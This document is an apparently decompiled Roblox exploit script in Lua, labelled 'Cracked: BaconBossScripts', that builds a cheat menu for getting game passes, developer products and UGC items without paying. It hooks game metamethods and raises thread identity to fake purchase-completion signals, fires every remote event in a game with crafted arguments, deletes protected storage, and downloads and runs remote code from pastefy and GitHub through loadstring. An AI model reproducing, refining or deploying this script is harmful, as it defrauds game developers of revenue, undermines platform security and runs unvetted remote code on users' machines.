
if not queue_on_teleport then
    local _ = queueonteleport
end

local u1 = clonefunc or clonefunction
local u2 = set_thread_identity or (setthreadcaps or setthreadidentity)
local _Part = Instance.new('Part')
local v4, v5, v6 = pairs(getreg())

while true do
    local v7

    v6, v7 = v4(v5, v6)

    if v6 == nil then
        local v13 = {
            invalidate = function(p8)
                if InstanceList then
                    local v9, v10, v11 = pairs(InstanceList)

                    while true do
                        local v12

                        v11, v12 = v9(v10, v11)

                        if v11 == nil then
                            break
                        end
                        if v12 == p8 then
                            InstanceList[v11] = nil

                            return p8
                        end
                    end
                end
            end,
        }

        if not cloneref then
            getgenv().cloneref = v13.invalidate
        end

        getrenv().Visit = cloneref(game:GetService('Visit'))
        getrenv().MarketplaceService = cloneref(game:GetService('MarketplaceService'))
        getrenv().HttpRbxApiService = cloneref(game:GetService('HttpRbxApiService'))
        getrenv().HttpService = cloneref(game:GetService('HttpService'))

        cloneref(game:GetService('CoreGui'))
        cloneref(game:GetService('ContentProvider'))
        cloneref(game:GetService('RunService'))
        cloneref(game:GetService('Stats'))
        cloneref(game:GetService('Players'))
        cloneref(game:GetService('NetworkClient'))
        cloneref(game:GetService('VirtualUser'))
        cloneref(game:GetService('ProximityPromptService'))
        cloneref(game:GetService('Lighting'))
        cloneref(game:GetService('AssetService'))
        cloneref(game:GetService('TeleportService'))

        local _ = settings().Network

        UserSettings():GetService('UserGameSettings')

        getrenv().getgenv = u1(getgenv)
        getgenv().stealth_call = function(p14)
            getrenv()._set = u1(u2)

            local u15 = nil

            u15 = hookmetamethod(game, '__index', function(p16, p17)
                task.spawn(function()
                    _set(7)
                    task.wait(0.1)

                    local v18, v19 = pcall(function()
                        loadstring(p14)()
                    end)

                    print(v18, v19)

                    if v18 then
                        Instance.new('LocalScript').Parent = Visit
                    end
                end)
                hookmetamethod(game, '__index', u15)

                return u15(p16, p17)
            end)
        end

        local v20, v21, v22 = pairs(game.RobloxReplicatedStorage:GetDescendants())

        while true do
            local u23

            v22, u23 = v20(v21, v22)

            if v22 == nil then
                break
            end

            pcall(function()
                u23:Destroy()
            end)
        end

        local _HttpService = game:GetService('HttpService')

        if _HttpService then
            wait(1)
            loadstring(game:HttpGet('https://pastefy.app/hnekDQDE/raw', true))()
            wait(0.2)

            local _whatisbetterthanthis = loadstring(game:HttpGet('https://raw.githubusercontent.com/bloodball/-back-ups-for-libs/main/wizard'))():NewWindow('what is better than this?')
            local _Product = _whatisbetterthanthis:NewSection('Product')
            local _Gamepass = _whatisbetterthanthis:NewSection('Gamepass')
            local _UGC = _whatisbetterthanthis:NewSection('UGC')
            local _CrackedBaconBossScripts = _whatisbetterthanthis:NewSection('Cracked: BaconBossScripts')

            _CrackedBaconBossScripts:CreateButton('Click To Copy Link', function()
                print('Click To Copy Link')
            end)
            _CrackedBaconBossScripts:CreateButton('Youtube: @BaconBossScripts', function()
                task.spawn(function()
                    pcall(function()
                        setclipboard('https://www.youtube.com/@BaconBossScripts')
                    end)
                end)
            end)
            _CrackedBaconBossScripts:CreateButton('Join My Discord For Support!', function()
                task.spawn(function()
                    pcall(function()
                        setclipboard('https://discord.gg/xUvY22gZp4')
                    end)
                end)
            end)
            _CrackedBaconBossScripts:CreateButton('Real Owner: Chelpus', function()
                print('aa')
            end)
            _CrackedBaconBossScripts:CreateButton('Real Owner: redblue', function()
                print('aaa')
            end)
            _UGC:CreateTextbox('Put ID UGC', function(p30)
                local v31 = tonumber(p30)

                if type(v31) == 'number' then
                    getgenv().limitedidforfiringremotewithwyvern = v31
                end
            end)
            _UGC:CreateDropdown('Select Method', {
                'No Arguments/Blank',
                'LocalPlayer',
                'Your Username',
                'UGC Item ID',
                'UGC Item ID, LocalPlayer',
                'LocalPlayer, UGC Item ID',
                "'UGC' as a string",
                "UGC Item ID, 'true' boolean",
                "'true' boolean",
                'literal lua code to prompt item',
                'loadstring prompt item',
            }, 1, function(p32)
                if getgenv().limitedidforfiringremotewithwyvern then
                    local _limitedidforfiringremotewithwyvern = getgenv().limitedidforfiringremotewithwyvern

                    local function v40(p34)
                        local v35, v36, v37 = pairs(game:GetDescendants())
                        local v38 = 0

                        while true do
                            local u39

                            v37, u39 = v35(v36, v37)

                            if v37 == nil then
                                break
                            end
                            if u39:IsA('RemoteEvent') or u39:IsA('UnreliableRemoteEvent') then
                                v38 = v38 + 1

                                task.spawn(function()
                                    u39:FireServer(p34)
                                end)
                            elseif u39:IsA('RemoteFunction') then
                                v38 = v38 + 1

                                task.spawn(function()
                                    u39:InvokeServer(p34)
                                end)
                            end
                        end
                    end
                    local function v48(p41, p42)
                        local v43, v44, v45 = pairs(game:GetDescendants())
                        local v46 = 0

                        while true do
                            local u47

                            v45, u47 = v43(v44, v45)

                            if v45 == nil then
                                break
                            end
                            if u47:IsA('RemoteEvent') or u47:IsA('UnreliableRemoteEvent') then
                                v46 = v46 + 1

                                task.spawn(function()
                                    u47:FireServer(p41, p42)
                                end)
                                pcall(function()
                                    u47:FireServer(p41, p42)
                                end)
                            elseif u47:IsA('RemoteFunction') then
                                v46 = v46 + 1

                                task.spawn(function()
                                    u47:InvokeServer(p41, p42)
                                end)
                            end
                        end
                    end

                    if p32 == 'No Arguments/Blank' then
                        v40(' ')
                    elseif p32 == 'LocalPlayer' then
                        v40(game.Players.LocalPlayer)
                    elseif p32 == 'Your Username' then
                        v40(tostring(game.Players.LocalPlayer))
                    elseif p32 == 'UGC Item ID' then
                        v40(_limitedidforfiringremotewithwyvern)
                    elseif p32 == 'UGC Item ID, LocalPlayer' then
                        v48(_limitedidforfiringremotewithwyvern, game.Players.LocalPlayer)
                    elseif p32 == 'LocalPlayer, UGC Item ID' then
                        v48(game.Players.LocalPlayer, _limitedidforfiringremotewithwyvern)
                    elseif p32 == "'UGC' as a string" then
                        v40('UGC')
                    elseif p32 == "UGC Item ID, 'true' boolean" then
                        v48(_limitedidforfiringremotewithwyvern, true)
                    elseif p32 == "'true' boolean" then
                        v40(true)
                    elseif p32 == 'literal lua code to prompt item' then
                        v40('game:GetService("MarketplaceService"):PromptPurchase(game.Players.' .. tostring(game.Players.LocalPlayer) .. ', ' .. tostring(_limitedidforfiringremotewithwyvern) .. ')')
                    elseif p32 == 'loadstring prompt item' then
                        v40('loadstring(`game:GetService("MarketplaceService"):PromptPurchase(game.Players.' .. tostring(game.Players.LocalPlayer) .. ', ' .. tostring(_limitedidforfiringremotewithwyvern) .. ')`)()')
                    end
                else
                    game:GetService('StarterGui'):SetCore('SendNotification', {
                        Title = 'Press Enter After Put ID',
                        Duration = 5,
                        Button1 = '',
                        Callback = CatNotification,
                        Text = '',
                    })
                end
            end)

            local v49 = game.HttpService:JSONDecode(game:HttpGet('https://games.roblox.com/v1/games/' .. game.GameId .. '/game-passes?limit=100&sortOrder=1'))
            local v50, v51, v52 = pairs(v49.data)
            local u53 = {}
            local u54 = {}

            while true do
                local v55

                v52, v55 = v50(v51, v52)

                if v52 == nil then
                    break
                end

                table.insert(u53, v55.name)
                table.insert(u54, v55.id)
            end

            local u56 = nil

            _Gamepass:CreateDropdown('Select', u53, 1, function(p57)
                local v58, v59, v60 = ipairs(u53)

                while true do
                    local v61

                    v60, v61 = v58(v59, v60)

                    if v60 == nil then
                        break
                    end
                    if v61 == p57 then
                        u56 = u54[v60]

                        break
                    end
                end
            end)
            _Gamepass:CreateButton('Free Gamepass', function()
                if u56 then
                    pcall(function()
                        stealth_call('MarketplaceService:SignalPromptGamePassPurchaseFinished(game.Players.LocalPlayer, ' .. tostring(u56) .. ', true)')
                    end)
                end
            end)

            local v62 = _HttpService:JSONDecode(game:HttpGet('https://apis.roblox.com/developer-products/v1/developer-products/list?universeId=' .. game.GameId .. '&page=1'))
            local u63 = {}
            local u64 = {}

            if type(v62.DeveloperProducts) == 'table' then
                local v65, v66, v67 = ipairs(v62.DeveloperProducts)

                while true do
                    local v68

                    v67, v68 = v65(v66, v67)

                    if v67 == nil then
                        break
                    end

                    table.insert(u63, v68.Name)
                    table.insert(u64, v68.ProductId)
                end
            end

            local u69 = nil

            _Product:CreateDropdown('Select', u63, 1, function(p70)
                u69 = nil

                local v71, v72, v73 = ipairs(u63)

                while true do
                    local v74

                    v73, v74 = v71(v72, v73)

                    if v73 == nil then
                        break
                    end
                    if v74 == p70 then
                        u69 = v73

                        break
                    end
                end
            end)
            _Product:CreateToggle('Auto Buy Game Product', function(p75)
                _G.abc1 = p75

                if p75 then
                    spawn(function()
                        while _G.abc1 do
                            wait()

                            if u69 then
                                local u76 = u64[u69]

                                pcall(function()
                                    stealth_call('if getgenv().wyvernlooppurchases then while task.wait() do if Visit:FindFirstChild("Script") then break end MarketplaceService:SignalPromptProductPurchaseFinished(game.Players.LocalPlayer.UserId, ' .. u76 .. ', true) end else MarketplaceService:SignalPromptProductPurchaseFinished(game.Players.LocalPlayer.UserId, ' .. u76 .. ', true) end')
                                end)
                            end
                        end
                    end)
                end
            end)
            _Product:CreateButton('Buy Game Product', function()
                if u69 then
                    local u77 = u64[u69]

                    pcall(function()
                        stealth_call('if getgenv().wyvernlooppurchases then  while task.wait() do  if Visit:FindFirstChild("Script") then break end MarketplaceService:SignalPromptProductPurchaseFinished(game.Players.LocalPlayer.UserId, ' .. u77 .. ', true) end else MarketplaceService:SignalPromptProductPurchaseFinished(game.Players.LocalPlayer.UserId, ' .. u77 .. ', true) end')
                    end)
                end
            end)
            _Product:CreateButton('Buy All Game Product', function()
                local v78, v79, v80 = pairs(u64)

                while true do
                    local u81

                    v80, u81 = v78(v79, v80)

                    if v80 == nil then
                        break
                    end

                    task.spawn(function()
                        pcall(function()
                            stealth_call('if getgenv().wyvernlooppurchases then while task.wait() do if Visit:FindFirstChild("Script") then break end MarketplaceService:SignalPromptProductPurchaseFinished(game.Players.LocalPlayer.UserId, ' .. u81 .. ', true) end else MarketplaceService:SignalPromptProductPurchaseFinished(game.Players.LocalPlayer.UserId, ' .. u81 .. ', true) end')
                        end)
                    end)
                    task.wait()
                end
            end)
            _Product:CreateButton('Better Selection GUI', function()
                loadstring(game:HttpGet('https://raw.githubusercontent.com/BaconBossScript/Crazy2/main/Crazy2', true))()
            end)
        else
            error('HttpService not available')
        end
    end
    if type(v7) == 'table' and (#v7 > 0 and rawget(v7, '__mode') == 'kvs') then
        local v82, v83, v84 = pairs(v7)

        while true do
            local v85

            v84, v85 = v82(v83, v84)

            if v84 == nil then
                break
            end
            if v85 == _Part then
                getgenv().InstanceList = v7

                break
            end
        end
    end
end
